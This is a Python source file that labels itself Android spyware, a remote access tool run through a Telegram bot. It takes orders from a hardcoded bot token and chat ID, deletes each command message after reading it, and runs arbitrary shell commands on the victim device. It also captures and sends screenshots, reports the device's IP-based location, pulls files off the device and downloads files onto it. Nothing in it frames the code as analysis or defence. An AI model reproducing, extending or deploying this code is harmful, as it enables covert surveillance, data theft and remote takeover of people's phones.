import os, platform, requests, subprocess, time

TOKEN = '8775243674:AAFDYHMs71FbAB4vlyXQxU3LOV53BDtvi34'
CHAT_ID = '7361880623'
processed_message_ids = []

def get_updates(offset=None):
    url = f"https://api.telegram.org/bot{TOKEN}/getUpdates"
    params = {'offset': offset, 'timeout': 60}
    resp = requests.get(url, params=params)
    return resp.json().get('result', []) if resp.status_code == 200 else []

def delete_message(message_id):
    url = f"https://api.telegram.org/bot{TOKEN}/deleteMessage"
    requests.get(url, params={'chat_id': CHAT_ID, 'message_id': message_id})

def execute_command(command):
    if command == 'cd ..':
        os.chdir('..')
        return "Changed directory to: " + os.getcwd()
    elif command == 'location':
        try:
            public_ip = requests.get('https://ifconfig.me/ip').text.strip()
            data = requests.get(f'http://ip-api.com/json/{public_ip}').json()
            return f"IP: {public_ip}\nCountry: {data.get('country')}\nRegion: {data.get('region')}\nCity: {data.get('city')}\nLat: {data.get('lat')}\nLon: {data.get('lon')}\nISP: {data.get('isp')}"
        except: return 'Location error'
    elif command == 'info':
        return f"System: {platform.system()}\nNode: {platform.node()}\nRelease: {platform.release()}\nMachine: {platform.machine()}\nProcessor: {platform.processor()}\nCPU Cores: {os.cpu_count()}"
    elif command == 'screenshot':
        os.system('screencap -p /sdcard/screen.png')
        send_file('/sdcard/screen.png')
        os.remove('/sdcard/screen.png')
        return "Screenshot sent."
    elif command == 'help':
        return '''HELP MENU – Android Spyware
shell <command>  → Run any shell command
screenshot       → Capture screen
info             → System info
location         → IP‑based location
download <file>  → Send file from target
get <url>        → Download file from internet
cd <dir>         → Change directory
cd ..            → Up one level'''
    elif command.startswith('download '):
        filename = command[9:].strip()
        if os.path.isfile(filename):
            send_file(filename)
            return f"Sent {filename}"
        else:
            return f"File {filename} not found"
    elif command.startswith('get '):
        url = command[4:].strip()
        try:
            r = requests.get(url)
            if r.status_code == 200:
                fname = url.split('/')[-1]
                with open(fname, 'wb') as f: f.write(r.content)
                return f"Downloaded {fname}"
            else: return f"HTTP {r.status_code}"
        except Exception as e: return str(e)
    elif command.startswith('cd '):
        foldername = command[3:].strip()
        try:
            os.chdir(foldername)
            return "Now in " + os.getcwd()
        except Exception as e: return str(e)
    else:
        try:
            result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
            return result.decode('utf-8').strip()
        except subprocess.CalledProcessError as e:
            return e.output.decode('utf-8').strip()

def send_file(filename):
    url = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
    with open(filename, 'rb') as f:
        requests.post(url, data={'chat_id': CHAT_ID}, files={'document': f})

def send_message(text):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    requests.get(url, params={'chat_id': CHAT_ID, 'text': text})

def handle_updates(updates):
    highest = 0
    for upd in updates:
        if 'message' in upd and 'text' in upd['message']:
            msg_text = upd['message']['text']
            msg_id = upd['message']['message_id']
            if msg_id in processed_message_ids: continue
            processed_message_ids.append(msg_id)
            delete_message(msg_id)
            result = execute_command(msg_text)
            if result: send_message(result)
        highest = max(highest, upd['update_id'])
    return highest

def main():
    offset = None
    while True:
        updates = get_updates(offset)
        if updates:
            offset = handle_updates(updates) + 1
            processed_message_ids.clear()
        time.sleep(1)

if __name__ == '__main__':
    main()
